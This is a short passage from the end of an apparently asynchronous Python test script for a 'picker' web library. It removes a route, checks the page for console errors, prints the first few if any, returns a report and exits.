        picker_web_lib.ROUTES.pop()

        results["no console errors"] = not page.errors
        if page.errors:
            print("ERRORS", page.errors[:5])
    return report(results)


sys.exit(asyncio.run(main()))
